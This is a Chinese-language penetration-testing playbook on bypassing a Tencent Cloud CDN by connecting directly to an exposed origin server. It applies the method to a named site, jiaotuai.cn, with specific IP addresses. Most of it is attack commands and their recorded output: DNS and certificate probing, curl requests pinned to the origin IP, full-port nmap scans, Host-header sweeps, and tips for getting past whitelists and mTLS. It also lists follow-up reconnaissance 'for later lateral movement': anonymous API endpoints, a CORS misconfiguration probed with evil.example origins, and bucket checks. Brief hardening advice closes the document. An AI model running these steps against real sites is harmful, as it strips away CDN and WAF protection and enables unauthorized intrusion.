# CDN 绕过 / 源站暴露 — 腾讯云 CDN（dnsv1）前置站

## 适用与原理
站点对外只给腾讯云 CDN（CNAME 形如 `*.cdn.dnsv1.com`，最终落到 `*.slt.sched.intlscdn.com`），但源站 nginx 的 80/443 对公网直接开放，且没有：
- 回源 IP 白名单（只放行 CDN 回源段）
- 源站 mTLS / 鉴权头校验
- 安全组只放行 CDN 回源段

结果：任何人以「业务域名做 SNI + Host，TCP 直连源站 IP」即可拿到与 CDN 完全一致的内容，CDN 上的缓存策略、限速、地域封禁、WAF 全部失效。

## 前置条件
- 能解析业务域名，看到 CNAME 进入 `cdn.dnsv1.com`（腾讯云 CDN）
- apex 域或某个未接 CDN 的子域直接解析到自有云主机（本目标 `jiaotuai.cn A 193.112.131.108`）
- 本机若配置了 HTTP 代理，必须对直连请求加 `--noproxy '*'`；否则代理会按 Host 分流，制造「打到了源站」的假象

## 步骤 1：定位源站 IP（不改任何配置）
```bash
dig +short www.jiaotuai.cn CNAME
# www.jiaotuai.cn.cdn.dnsv1.com.
# rub42uai.slt.sched.intlscdn.com.
dig +short www.jiaotuai.cn A
# 43.168.34.203 / 43.168.34.115 / 101.33.21.122 / 101.33.21.144 / 101.33.21.239 / 43.174.171.101  ← CDN 边缘

dig +short jiaotuai.cn A
# 193.112.131.108   ← 非 CDN 段，疑似源站
```
交叉确认：把同证书 SAN 的子域（`api.`、`static.`、`bate.`、`jev.`）全部解析一遍，不走 CDN 的那个就是源站。本目标 `bate→43.138.136.83`、`jev→119.28.75.148` 也是直连。

## 步骤 2：证书对照（源站独立暴露的直接证据）
```bash
# CDN 侧
echo | openssl s_client -connect www.jiaotuai.cn:443 -servername www.jiaotuai.cn 2>/dev/null \
  | openssl x509 -noout -issuer -subject -dates -ext subjectAltName
# issuer=C=CN,O=TrustAsia Technologies, Inc.,CN=TrustAsia DV TLS RSA CA 2024
# subject=CN=jiaotuai.cn / SAN=jiaotuai.cn,www.jiaotuai.cn

# 源站侧
echo | openssl s_client -connect 193.112.131.108:443 -servername www.jiaotuai.cn 2>/dev/null \
  | openssl x509 -noout -issuer -subject -dates -ext subjectAltName
# issuer=C=US,O=Let's Encrypt,CN=YR1
# notBefore=Nov 11 04:45:29 2026 / notAfter=Feb  9 04:45:28 2027
# SAN 同上
```
两家 CA 不同且源站证书签发时间更晚 → 源站自己在直接对外提供 TLS，而不是只接受 CDN 回源。

## 步骤 3：直连源站取内容并做字节对照（判据核心）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# CDN 基线
curl -sk -A "$UA" -o cdn.html \
  -w 'CDN    %{http_code} %{size_download} %{remote_ip}\n' \
  'https://www.jiaotuai.cn/studio?sessionId=4860073e-21cb-4833-9439-f9eed96a382b'

# 源站直连（关键：--noproxy '*' + --resolve 固定 IP）
curl -sk -A "$UA" --noproxy '*' \
  --resolve www.jiaotuai.cn:443:193.112.131.108 -o origin.html \
  -w 'ORIGIN %{http_code} %{size_download} %{remote_ip}\n' \
  'https://www.jiaotuai.cn/studio?sessionId=4860073e-21cb-4833-9439-f9eed96a382b'

sha256sum cdn.html origin.html
cmp -s cdn.html origin.html && echo IDENTICAL=YES || echo IDENTICAL=NO
```
本目标回显：
```
CDN    200 40894 127.0.0.1        (经本地代理)
ORIGIN 200 40894 193.112.131.108  (无代理直连)
f21f867882ed2e6bc9c82c658170e01fb0eff56aa63c904c18d6856690c68acd  cdn.html
f21f867882ed2e6bc9c82c658170e01fb0eff56aa63c904c18d6856690c68acd  origin.html
IDENTICAL=YES
```
静态资源二次验证：
```bash
curl -sk -A "$UA" --noproxy '*' --resolve www.jiaotuai.cn:443:193.112.131.108 \
  -o o.js -w 'origin %{http_code} %{size_download}\n' \
  https://www.jiaotuai.cn/assets/app-Do-Sh9ZW.js
curl -sk -A "$UA" -o c.js -w 'cdn    %{http_code} %{size_download}\n' \
  https://www.jiaotuai.cn/assets/app-Do-Sh9ZW.js
sha256sum o.js c.js
# 两者均 200 / 13871B / ee6269076a1b0b50842d5478bab5b4cd5fd9578508a2a0cf5bd016f210e958a7
```

## 步骤 4：暴露面与旁路资产
```bash
nmap -Pn -sT -p- --min-rate 1500 193.112.131.108
# 80/tcp open http
# 443/tcp open https
# 8888/tcp open sun-answerbook
# 22/tcp closed

nmap -Pn -sT --open -p 22,80,443,4343,8088,8089,9101 43.138.136.83 119.28.75.148
# 43.138.136.83(bate): 22/80/443/4343/8088/8089/9101
# 119.28.75.148(jev):  22/80/443/8888
```
8888 指纹：
```bash
curl -sk --noproxy '*' -D - -o /dev/null http://193.112.131.108:8888/
# HTTP/1.1 404 Not Found
# Server: nginx
# Content-Length: 146
# Set-Cookie: 3e90df4cfdf2f24b85f9baef16ed1444=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Path=/
```
Host 矩阵（8888 对所有 Host 都是同一默认 404）：
```bash
for h in www.jiaotuai.cn api.jiaotuai.cn static.jiaotuai.cn bate.jiaotuai.cn jev.jiaotuai.cn localhost; do
  curl -sk --noproxy '*' -H "Host: $h" -o /dev/null \
    -w "$h %{http_code} %{size_download}\n" http://193.112.131.108:8888/
done
# 全部 404 / 146
```
443 的 Host 矩阵（只有 www/jiaotuai.cn 命中真实站点，其余为 nginx 默认 404/138B）：
```bash
for h in www.jiaotuai.cn api.jiaotuai.cn static.jiaotuai.cn bate.jiaotuai.cn jev.jiaotuai.cn jiaotuai.cn 127.0.0.1; do
  curl -sk --noproxy '*' --resolve "$h:443:193.112.131.108" -o /dev/null \
    -w "$h %{http_code} %{size_download}\n" "https://$h/"
done
# www       200 26063 (首页)
# jiaotuai  301 162  -> https://www.jiaotuai.cn/
# 其余      200 138 (nginx 默认 404 页面)
```

## 判据（三缺一不算成立）
1. **DNS**：业务域 CNAME 进 CDN，同时存在 apex/子域 A 记录指向非 CDN 段的自有云主机。
2. **TLS**：源站证书 issuer 与 CDN 证书 issuer 不同（本例 Let's Encrypt YR1 vs TrustAsia DV TLS RSA CA 2024），且 SAN 覆盖业务域名。
3. **内容**：`--resolve` 直连返回 200，`size_download` 与 CDN 响应一致且 `sha256sum` 相同；`%{remote_ip}` 必须等于源站 IP。
4. **排除代理假象**：不带 `--noproxy '*'` 时 `%{remote_ip}` 为 `127.0.0.1`，结论无效。

## 失败时的常见原因
- **本地代理按 Host 分流**：看到 remote_ip=127.0.0.1 却以为打到了源站。加 `--noproxy '*'` 或在 VPS 上直连复测。
- **SNI 没带/写错**：源站 nginx 落到默认 vhost，返回 404/138B；必须 `--resolve 域名:443:IP` 或 `openssl s_client -servername`。
- **源站只放行 CDN 回源段**：TLS 握手超时或返回 403/444，此时该路径不通。
- **源站要求 mTLS 或回源鉴权头**：握手阶段报证书请求/403，需换思路（找未接 CDN 的兄弟子域）。
- **CDN 开启回源 Host 改写**：源站若只认内部 Host，逐个尝试兄弟子域 Host 头。
- **HTTP/3/QUIC 优先**：curl 加 `--http1.1`/`--http2` 避免 UDP 被出口策略丢弃。
- **证书 SAN 不含业务域**：加 `-k` 继续验证，但结论里注明证书不匹配。

## 同轮附带验证（同一目标，供后续横向）
- `api.jiaotuai.cn` 直接解析到 `101.33.236.64`（Let's Encrypt YR1），未走 CDN；其 nginx 对 `/actuator/*`、`/v3/api-docs` 返回 403（548B），双斜杠、大小写、URL 编码、`;.js`、尾随空格等 13 种变体均未绕过。
- 匿名可读：
  - `GET /api/v1/ai/queryModels` → 200 / 50128B（18 个模型配置、分辨率、计费字段）
  - `GET /api/v1/productSet/init` → 200 / 35415B（designer code、COS 图标 URL）
  - `GET /api/v1/productSet/models` → 200 / 32961B
  - `GET /api/v1/user/all` → 200 / 3047B（国家码表）
  - `GET /api/v1/notice/getHomePopup`、`/api/v1/notice/getRemind` → 200
  - `GET /api/v1/user/queryPoints` → 200 `{"points":"20","signPoints":"15"}`
- CORS 误配：`Origin: https://evil.example`、`null`、`https://www.jiaotuai.cn.evil.example` 均被原样反射，且 `access-control-allow-credentials: true`；OPTIONS 预检 200。
- 权限面：`/api/v1/upload/*/token`、`/api/v1/order/createOrder`、`/api/v1/user/getInfo`、`/api/v1/sign/*`、`/api/v1/asset/*`、`/api/v1/image/*` 统一返回：
```json
{"code":401,"msg":"认证失败，无法访问系统资源"}
```
- 登录为手机号+国家码+短信码（无密码），`sendPhoneCode` 返回 `触发号码天级流控Permits:40`。
- COS 桶 `jiaotu-static-1329947823` 匿名列举返回 403 AccessDenied。

## 加固配置（防守方）
1. 安全组/防火墙只放行腾讯云 CDN 回源 IP 段到源站 80/443，其余一律拒绝。
2. nginx 增加回源校验（自定义头 + 源站校验，或 mTLS）。
3. 源站 8888 管理端口不对公网开放；兄弟资产 22 端口限制来源。
4. apex 不要直接解析到源站，或源站仅监听内网；证书签发不构成保护。